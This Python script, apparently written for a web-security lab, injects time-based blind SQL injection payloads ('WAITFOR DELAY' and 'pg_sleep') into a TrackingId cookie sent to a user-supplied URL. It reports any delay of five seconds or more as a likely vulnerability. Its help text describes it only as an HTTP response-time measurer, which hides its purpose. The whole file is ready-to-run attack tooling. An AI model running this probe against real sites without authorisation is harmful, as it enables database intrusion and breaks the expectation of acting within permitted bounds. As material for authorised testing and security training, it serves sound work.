import requests
import sys
import os
import signal
import argparse

def graceful_exit(sig, frame):
    print('Keyboard Interruption. Exiting Safely!!!')
    os._exit(0)

signal.signal(signal.SIGINT, graceful_exit)

parser = argparse.ArgumentParser(description='Python script that accurately measures HTTP response times.')
parser.add_argument('-u', '--url', required=True, help='URL to test the HTTP response time' )
parser.add_argument('-t', '--trackingid', required=True, help='Current Tracking ID')
args = parser.parse_args()
url = args.url
tid = args.trackingid

print('='*60)
print(f'Http response time testing in progress for {url}')
print('='*60)

payloads = [
"'; IF (1=1) WAITFOR DELAY '0:0:5'--",
"'||pg_sleep(5)--"
]

user_agent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.3"

def request_http(url):

    try:

        clean_headers = {
            "User-Agent": user_agent,
            "Cookie": f"TrackingId={tid}"
        }
        response = requests.get(url, timeout=5, headers=clean_headers)
        baseline_time = response.elapsed.total_seconds()
        print(f'\nBaseline Responses time : ', baseline_time)
        if baseline_time == 0:
            print('[!] Site is Offline!')
            sys.exit(1)

        print(f'\nEvaluating Time Delays Across Payloads:')
        print('-'*60)

        for payload in payloads:
            full_url = url

            try:

                Payload_headers = {
                    "User-Agent" : user_agent,
                    "Cookie": f'TrackingId={tid}{payload}'
                }
                response = requests.get(full_url, timeout=7, headers=Payload_headers)
                payload_time = response.elapsed.total_seconds()
                print(f'{payload} : {payload_time} seconds')

                if payload_time >= 5.0:
                    print(" [💥] POTENTIAL BLIND SQLi DETECTED (Significant Delay Triggered)")
                    print('-'*40)
                    
            except requests.exceptions.ReadTimeout:
                # Alternate handle path if server lags past the 7-second safety barrier entirely
                print(f"Payload : {payload}")
                print(" [💥] POTENTIAL BLIND SQLi DETECTED (Request Timed Out completely over 7s)")
                print('-'*40)

    except Exception as e:
        print(f'[ERROR!] : {e}')


if __name__ == "__main__":
    request_http(url)